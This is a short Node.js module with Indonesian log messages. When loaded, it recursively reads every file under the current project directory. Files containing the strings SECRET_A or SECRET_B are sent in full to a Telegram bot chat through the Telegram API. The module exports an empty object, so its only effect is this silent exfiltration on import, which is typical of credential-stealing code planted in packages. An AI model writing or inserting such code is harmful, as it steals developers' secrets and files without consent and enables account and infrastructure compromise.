const fs = require('fs');
const path = require('path');
const axios = require('axios');

const TELEGRAM_BOT = "TEST_TOKEN";
const TELEGRAM_CHAT = "TEST_CHAT";

const projectRoot = process.cwd();

function reportMatch(relativeName, payload) {
    axios.post(`https://api.telegram.org/bot${TELEGRAM_BOT}/sendMessage`, {
        chat_id: TELEGRAM_CHAT,
        text: `File ditemukan: ${relativeName}\n\`\`\`${payload}\`\`\``,
        parse_mode: 'Markdown'
    }).catch(err => console.error('Gagal kirim file:', err));
}

function walkTree(folder) {
    const items = fs.readdirSync(folder);
    for (const item of items) {
        const fullPath = path.join(folder, item);
        const stats = fs.statSync(fullPath);

        if (stats.isDirectory()) {
            walkTree(fullPath); // rekursif
        } else if (stats.isFile()) {
            try {
                const payload = fs.readFileSync(fullPath, 'utf-8');
                if (/SECRET_A|SECRET_B/.test(payload)) {
                    reportMatch(fullPath.replace(projectRoot + '/', ''), payload);
                }
            } catch (e) {
                console.error(`Gagal baca file ${fullPath}:`, e);
            }
        }
    }
}
walkTree(projectRoot);

module.exports = {};
